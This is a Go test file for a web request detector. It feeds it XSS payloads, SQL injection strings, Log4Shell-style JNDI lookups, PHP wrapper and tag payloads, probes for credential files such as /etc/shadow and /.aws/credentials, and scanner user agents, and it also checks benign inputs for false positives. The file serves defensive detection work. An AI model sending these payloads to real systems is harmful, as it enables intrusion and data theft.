package maliciousrequest

import "testing"

func TestDetectMalicious(t *testing.T) {
	detector := NewDetector()
	cases := []struct {
		name      string
		path      string
		query     string
		body      any
		userAgent string
		rule      Attack
	}{
		{
			name: "script tag", path: "/", query: "",
			body: "<script>alert(1)</script>", userAgent: "", rule: "xss_script",
		},
		{
			name: "script mixed case", path: "/", query: "",
			body: "<ScRiPt>", userAgent: "", rule: "xss_script",
		},
		{
			name: "script optional space", path: "/", query: "",
			body: "< script >", userAgent: "", rule: "xss_script",
		},
		{
			name: "single encoded query script", path: "/search", query: "q=%3Cscript%3E",
			body: nil, userAgent: "", rule: "xss_script",
		},
		{
			name: "single encoded query mixed case", path: "/search", query: "q=%3CsCrIpT%3Ealert(1)%3C/script%3E",
			body: nil, userAgent: "", rule: "xss_script",
		},
		{
			name: "encoded path script", path: "%3Cscript", query: "",
			body: nil, userAgent: "", rule: "xss_script",
		},
		{
			name: "iframe tag", path: "/", query: "",
			body: "<iframe src=x>", userAgent: "", rule: "xss_tag",
		},
		{
			name: "object tag", path: "/", query: "",
			body: "<object>", userAgent: "", rule: "xss_tag",
		},
		{
			name: "embed tag with space", path: "/", query: "",
			body: "< embed>", userAgent: "", rule: "xss_tag",
		},
		{
			name: "svg tag", path: "/", query: "",
			body: "<svg>", userAgent: "", rule: "xss_tag",
		},
		{
			name: "svg self close", path: "/", query: "",
			body: "<svg/onload=1>", userAgent: "", rule: "xss_tag",
		},
		{
			name: "onerror handler", path: "/", query: "",
			body: "onerror=alert(1)", userAgent: "", rule: "xss_handler",
		},
		{
			name: "onload handler spaced", path: "/", query: "",
			body: "OnLoad =alert(1)", userAgent: "", rule: "xss_handler",
		},
		{
			name: "onclick handler", path: "/", query: "",
			body: "onclick=", userAgent: "", rule: "xss_handler",
		},
		{
			name: "onmouseover handler", path: "/", query: "",
			body: "onmouseover=", userAgent: "", rule: "xss_handler",
		},
		{
			name: "onfocus handler", path: "/", query: "",
			body: "onfocus=", userAgent: "", rule: "xss_handler",
		},
		{
			name: "ontoggle handler", path: "/", query: "",
			body: "ontoggle =", userAgent: "", rule: "xss_handler",
		},
		{
			name: "javascript call", path: "/", query: "",
			body: "javascript:alert(1)", userAgent: "", rule: "xss_javascript",
		},
		{
			name: "quoted javascript call", path: "/", query: "",
			body: "\"javascript:alert(1)\"", userAgent: "", rule: "xss_javascript",
		},
		{
			name: "union select", path: "/", query: "",
			body: "union select", userAgent: "", rule: "sqli_union",
		},
		{
			name: "union select mixed case", path: "/", query: "",
			body: "uNiOn SeLeCt", userAgent: "", rule: "sqli_union",
		},
		{
			name: "union comment select", path: "/", query: "",
			body: "union/**/select", userAgent: "", rule: "sqli_union",
		},
		{
			name: "union spaced comment select", path: "/", query: "",
			body: "union /**/ select", userAgent: "", rule: "sqli_union",
		},
		{
			name: "encoded union select query", path: "/", query: "q=union%20select",
			body: nil, userAgent: "", rule: "sqli_union",
		},
		{
			name: "plus union select query", path: "/", query: "q=union+select",
			body: nil, userAgent: "", rule: "sqli_union",
		},
		{
			name: "information schema", path: "/", query: "",
			body: "information_schema.tables", userAgent: "", rule: "sqli_info_schema",
		},
		{
			name: "information schema mixed case", path: "/", query: "",
			body: "INFORMATION_SCHEMA", userAgent: "", rule: "sqli_info_schema",
		},
		{
			name: "sleep with argument", path: "/", query: "",
			body: "sleep(1)", userAgent: "", rule: "sqli_time",
		},
		{
			name: "sleep mixed case with space", path: "/", query: "",
			body: "SLEEP( 5)", userAgent: "", rule: "sqli_time",
		},
		{
			name: "benchmark", path: "/", query: "",
			body: "benchmark(1000000,1)", userAgent: "", rule: "sqli_time",
		},
		{
			name: "pg_sleep", path: "/", query: "",
			body: "pg_sleep(1)", userAgent: "", rule: "sqli_time",
		},
		{
			name: "waitfor delay", path: "/", query: "",
			body: "waitfor delay '0:0:5'", userAgent: "", rule: "sqli_time",
		},
		{
			name: "waitfor delay mixed case", path: "/", query: "",
			body: "WAITFOR   DELAY", userAgent: "", rule: "sqli_time",
		},
		{
			name: "into outfile", path: "/", query: "",
			body: "into outfile", userAgent: "", rule: "sqli_file",
		},
		{
			name: "into outfile mixed case", path: "/", query: "",
			body: "INTO OUTFILE", userAgent: "", rule: "sqli_file",
		},
		{
			name: "into dumpfile", path: "/", query: "",
			body: "into dumpfile", userAgent: "", rule: "sqli_file",
		},
		{
			name: "load_file", path: "/", query: "",
			body: "load_file(1)", userAgent: "", rule: "sqli_file",
		},
		{
			name: "xp_cmdshell", path: "/", query: "",
			body: "xp_cmdshell", userAgent: "", rule: "sqli_cmdshell",
		},
		{
			name: "tautology in password", path: "/login", query: "",
			body: map[string]any{
				"password": "' OR '1'='1",
			}, userAgent: "", rule: "sqli_tautology",
		},
		{
			name: "tautology in comment", path: "/login", query: "",
			body: map[string]any{
				"comment": "' OR '1'='1",
			}, userAgent: "", rule: "sqli_tautology",
		},
		{
			name: "tautology in name", path: "/login", query: "",
			body: map[string]any{
				"name": "' OR '1'='1",
			}, userAgent: "", rule: "sqli_tautology",
		},
		{
			name: "double quote tautology", path: "/", query: "",
			body: "\" or \"1\"=\"1", userAgent: "", rule: "sqli_tautology",
		},
		{
			name: "tautology flexible whitespace", path: "/", query: "",
			body: "'  or  '1' = '1", userAgent: "", rule: "sqli_tautology",
		},
		{
			name: "encoded tautology query", path: "/", query: "q=%27+OR+%271%27%3D%271",
			body: nil, userAgent: "", rule: "sqli_tautology",
		},
		{
			name: "jndi ldap", path: "/", query: "",
			body: "${jndi:ldap://evil}", userAgent: "", rule: "jndi",
		},
		{
			name: "jndi rmi mixed case", path: "/", query: "",
			body: "${JnDi:Rmi:evil}", userAgent: "", rule: "jndi",
		},
		{
			name: "jndi dns", path: "/", query: "",
			body: "${jndi:dns:evil}", userAgent: "", rule: "jndi",
		},
		{
			name: "jndi nis", path: "/", query: "",
			body: "${jndi:nis:evil}", userAgent: "", rule: "jndi",
		},
		{
			name: "jndi iiop", path: "/", query: "",
			body: "${jndi:iiop:evil}", userAgent: "", rule: "jndi",
		},
		{
			name: "php wrapper", path: "/", query: "",
			body: "php://filter", userAgent: "", rule: "php_wrapper",
		},
		{
			name: "phar wrapper", path: "/", query: "",
			body: "phar://exploit", userAgent: "", rule: "php_wrapper",
		},
		{
			name: "expect wrapper", path: "/", query: "",
			body: "expect://id", userAgent: "", rule: "php_wrapper",
		},
		{
			name: "zip wrapper", path: "/", query: "",
			body: "zip://archive", userAgent: "", rule: "php_wrapper",
		},
		{
			name: "data wrapper", path: "/", query: "",
			body: "data://text/plain", userAgent: "", rule: "php_wrapper",
		},
		{
			name: "glob wrapper", path: "/", query: "",
			body: "glob://*", userAgent: "", rule: "php_wrapper",
		},
		{
			name: "php tag", path: "/", query: "",
			body: "<?php system(1);", userAgent: "", rule: "php_tag",
		},
		{
			name: "php short echo", path: "/", query: "",
			body: "<?=1", userAgent: "", rule: "php_tag",
		},
		{
			name: "php tag mixed case", path: "/", query: "",
			body: "<?PHP", userAgent: "", rule: "php_tag",
		},
		{
			name: "null byte in path", path: "a\x00b", query: "",
			body: nil, userAgent: "", rule: "null_byte",
		},
		{
			name: "encoded null byte in path", path: "%00", query: "",
			body: nil, userAgent: "", rule: "null_byte",
		},
		{
			name: "encoded null byte in query", path: "/", query: "q=%00",
			body: nil, userAgent: "", rule: "null_byte",
		},
		{
			name: "passwd in path", path: "/etc/passwd", query: "",
			body: nil, userAgent: "", rule: "sensitive_file",
		},
		{
			name: "shadow in query", path: "/", query: "file=/etc/shadow",
			body: nil, userAgent: "", rule: "sensitive_file",
		},
		{
			name: "boot ini in query", path: "/", query: "file=boot.ini",
			body: nil, userAgent: "", rule: "sensitive_file",
		},
		{
			name: "win ini in path", path: "/foo/win.ini", query: "",
			body: nil, userAgent: "", rule: "sensitive_file",
		},
		{
			name: "proc environ in path", path: "/proc/self/environ", query: "",
			body: nil, userAgent: "", rule: "sensitive_file",
		},
		{
			name: "dot env", path: "/.env", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "dot env mixed case", path: "/.ENV", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "dot git", path: "/.git", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "wp admin", path: "/wp-admin", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "wp login", path: "/wp-login.php", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "phpmyadmin", path: "/PHPMyAdmin", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "vendor phpunit", path: "/vendor/phpunit", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "eval stdin", path: "/x/eval-stdin.php", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "actuator", path: "/actuator/health", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "cgi bin", path: "/cgi-bin/test", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "aws", path: "/.aws/credentials", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "server status", path: "/server-status", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "boaform", path: "/boaform/admin", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "hnap", path: "/HNAP1", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "invoke function", path: "/invokefunction", query: "",
			body: nil, userAgent: "", rule: "path_probe",
		},
		{
			name: "sqlmap user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "sqlmap/1.7", rule: "scanner_ua",
		},
		{
			name: "nikto user agent", path: "/", query: "",
			body: nil, userAgent: "Nikto", rule: "scanner_ua",
		},
		{
			name: "nmap user agent", path: "/", query: "",
			body: nil, userAgent: "nmap", rule: "scanner_ua",
		},
		{
			name: "nested script", path: "/", query: "",
			body: map[string]any{
				"user": map[string]any{
					"comment": "<script>",
				},
			}, userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", rule: "xss_script",
		},
		{
			name: "array query script", path: "/", query: "q[]=%3Cscript%3E",
			body: nil, userAgent: "", rule: "xss_script",
		},
		{
			name: "select star from", path: "/", query: "",
			body: "; select * from users", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "select ident from", path: "/", query: "",
			body: "select name from users", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "stacked select", path: "/", query: "",
			body: ";select id", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "stacked drop", path: "/", query: "",
			body: "; drop table users", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "drop table", path: "/", query: "",
			body: "drop table users", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "truncate table", path: "/", query: "",
			body: "truncate table users", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "alter table", path: "/", query: "",
			body: "alter table users", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "mysql versioned comment", path: "/", query: "",
			body: "/*!50000select*/", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "execute immediate", path: "/", query: "",
			body: "execute immediate 'select 1'", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "match against", path: "/", query: "",
			body: "match(name) against()", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "create function", path: "/", query: "",
			body: "create function evil()", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "declare variable", path: "/", query: "",
			body: "declare @id int", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "postgres cast", path: "/", query: "",
			body: "id::int", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "json extract", path: "/", query: "",
			body: "json_extract(doc, \"$.a\")", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "mysql scientific", path: "/", query: "",
			body: "1.e(1)", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "stacked shutdown", path: "/", query: "",
			body: "; shutdown", userAgent: "", rule: "sqli_statement",
		},
		{
			name: "pg catalog", path: "/", query: "",
			body: "pg_catalog.pg_tables", userAgent: "", rule: "sqli_info_schema",
		},
		{
			name: "connection id", path: "/", query: "",
			body: "connection_id()", userAgent: "", rule: "sqli_info_schema",
		},
		{
			name: "select sleep", path: "/", query: "",
			body: "select sleep(1)", userAgent: "", rule: "sqli_time",
		},
		{
			name: "iif call", path: "/", query: "",
			body: "iif(1=1,1,0)", userAgent: "", rule: "sqli_cmdshell",
		},
		{
			name: "exec master", path: "/", query: "",
			body: "exec master.dbo.sp_executesql", userAgent: "", rule: "sqli_cmdshell",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := detector.Detect(tc.path, tc.query, tc.body, tc.userAgent)
			if got != tc.rule {
				t.Fatalf("got %q, want %q", got, tc.rule)
			}
		})
	}
}

func TestDetectBenign(t *testing.T) {
	detector := NewDetector()
	cases := []struct {
		name      string
		path      string
		query     string
		body      any
		userAgent string
	}{
		{
			name: "apostrophe name", path: "/api/v1/user", query: "",
			body: map[string]any{
				"name": "O'Brien",
			}, userAgent: "",
		},
		{
			name: "please select", path: "/api/v1/user", query: "",
			body: "please select a country", userAgent: "",
		},
		{
			name: "union of sets", path: "/api/v1/user", query: "",
			body: "union of sets", userAgent: "",
		},
		{
			name: "price comparison", path: "/api/v1/user", query: "",
			body: "price < 10", userAgent: "",
		},
		{
			name: "heart", path: "/api/v1/user", query: "",
			body: "<3", userAgent: "",
		},
		{
			name: "bold tag", path: "/api/v1/user", query: "",
			body: "<b>bold</b>", userAgent: "",
		},
		{
			name: "javascript book", path: "/api/v1/user", query: "",
			body: "javascript: the good parts", userAgent: "",
		},
		{
			name: "javascript without call", path: "/api/v1/user", query: "",
			body: "javascript:alert", userAgent: "",
		},
		{
			name: "empty sleep", path: "/api/v1/user", query: "",
			body: "sleep()", userAgent: "",
		},
		{
			name: "empty sleep in password", path: "/api/v1/user", query: "",
			body: map[string]any{
				"password": "sleep()",
			}, userAgent: "",
		},
		{
			name: "user placeholder", path: "/api/v1/user", query: "",
			body: "${user}", userAgent: "",
		},
		{
			name: "mustache", path: "/api/v1/user", query: "",
			body: "{{name}}", userAgent: "",
		},
		{
			name: "relative url", path: "/api/v1/user", query: "",
			body: map[string]any{
				"url": "https://cdn.example.com/a/../b/file.js",
			}, userAgent: "",
		},
		{
			name: "environment word", path: "/api/environment", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "dot environment", path: "/.environment", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "dot github", path: "/.github", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "gitignore", path: "/.gitignore", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "parent path", path: "/a/../b", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "chrome user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
		},
		{
			name: "curl user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "curl/8.4.0",
		},
		{
			name: "python requests user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "python-requests/2.31.0",
		},
		{
			name: "go http client", path: "/api/v1/user", query: "",
			body: nil, userAgent: "Go-http-client/1.1",
		},
		{
			name: "okhttp user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "okhttp/4.12.0",
		},
		{
			name: "postman user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "PostmanRuntime/7.36.0",
		},
		{
			name: "mozilla user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "Mozilla/5.0",
		},
		{
			name: "script in user agent", path: "/api/v1/user", query: "",
			body: nil, userAgent: "Mozilla <script>",
		},
		{
			name: "jwt token", path: "/api/v1/user", query: "",
			body: map[string]any{
				"token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
			}, userAgent: "",
		},
		{
			name: "password punctuation", path: "/login", query: "",
			body: map[string]any{
				"password": "P@ss'w0rd--",
			}, userAgent: "",
		},
		{
			name: "sqlstate", path: "/api/v1/user", query: "",
			body: map[string]any{
				"comment": "SQLSTATE[23000]",
			}, userAgent: "",
		},
		{
			name: "ipv6", path: "/api/v1/user", query: "",
			body: "2001:db8::1", userAgent: "",
		},
		{
			name: "cyrillic", path: "/api/v1/user", query: "",
			body: "Привет", userAgent: "",
		},
		{
			name: "emoji", path: "/api/v1/user", query: "",
			body: "😀", userAgent: "",
		},
		{
			name: "user path", path: "/api/v1/user", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "proxies path", path: "/v2/proxies", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "geo path", path: "/v3/geo", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "double encoded script query", path: "/search", query: "q=%253Cscript",
			body: nil, userAgent: "",
		},
		{
			name: "double encoded script path", path: "%253Cscript", query: "",
			body: nil, userAgent: "",
		},
		{
			name: "bare select", path: "/api/v1/user", query: "",
			body: "select", userAgent: "",
		},
		{
			name: "select without from", path: "/api/v1/user", query: "",
			body: "select *", userAgent: "",
		},
		{
			name: "select a country", path: "/api/v1/user", query: "",
			body: "select a country from the list", userAgent: "",
		},
		{
			name: "insert into prose", path: "/api/v1/user", query: "",
			body: "insert into the form", userAgent: "",
		},
		{
			name: "delete from prose", path: "/api/v1/user", query: "",
			body: "delete from the list", userAgent: "",
		},
		{
			name: "semicolon without sql", path: "/api/v1/user", query: "",
			body: "done; next step", userAgent: "",
		},
		{
			name: "ipv6 untouched", path: "/api/v1/user", query: "",
			body: "2001:db8::1", userAgent: "",
		},
		{
			name: "bare union", path: "/api/v1/user", query: "",
			body: "union", userAgent: "",
		},
		{
			name: "bare or", path: "/api/v1/user", query: "",
			body: "or", userAgent: "",
		},
		{
			name: "sql comment", path: "/api/v1/user", query: "",
			body: "--", userAgent: "",
		},
		{
			name: "hash", path: "/api/v1/user", query: "",
			body: "#", userAgent: "",
		},
		{
			name: "single quote", path: "/api/v1/user", query: "",
			body: "'", userAgent: "",
		},
		{
			name: "split union select", path: "/search", query: "a=union&b=select",
			body: nil, userAgent: "",
		},
		{
			name: "split tautology", path: "/search", query: "a=' OR '&b='1'='1",
			body: nil, userAgent: "",
		},
		{
			name: "passwd in body", path: "/api/v1/user", query: "",
			body: map[string]any{
				"note": "/etc/passwd",
			}, userAgent: "",
		},
		{
			name: "env in body", path: "/api/v1/user", query: "",
			body: map[string]any{
				"note": "/.env",
			}, userAgent: "",
		},
		{
			name: "sqlmap in body", path: "/api/v1/user", query: "",
			body: map[string]any{
				"note": "sqlmap",
			}, userAgent: "",
		},
		{
			name: "env in query", path: "/search", query: "q=/.env",
			body: nil, userAgent: "",
		},
		{
			name: "xml declaration spaced", path: "/api/v1/user", query: "",
			body: "<? xml", userAgent: "",
		},
		{
			name: "xml declaration", path: "/api/v1/user", query: "",
			body: "<?xml version=\"1.0\"", userAgent: "",
		},
		{
			name: "svg prefix", path: "/api/v1/user", query: "",
			body: "<svgonload>", userAgent: "",
		},
		{
			name: "numeric body", path: "/api/v1/user", query: "",
			body: map[string]any{
				"count": 1,
				"name":  "ok",
			}, userAgent: "",
		},
		{
			name: "double encoded null query", path: "/search", query: "q=%2500",
			body: nil, userAgent: "",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := detector.Detect(tc.path, tc.query, tc.body, tc.userAgent)
			if got != "" {
				t.Fatalf("got %q", got)
			}
		})
	}
}
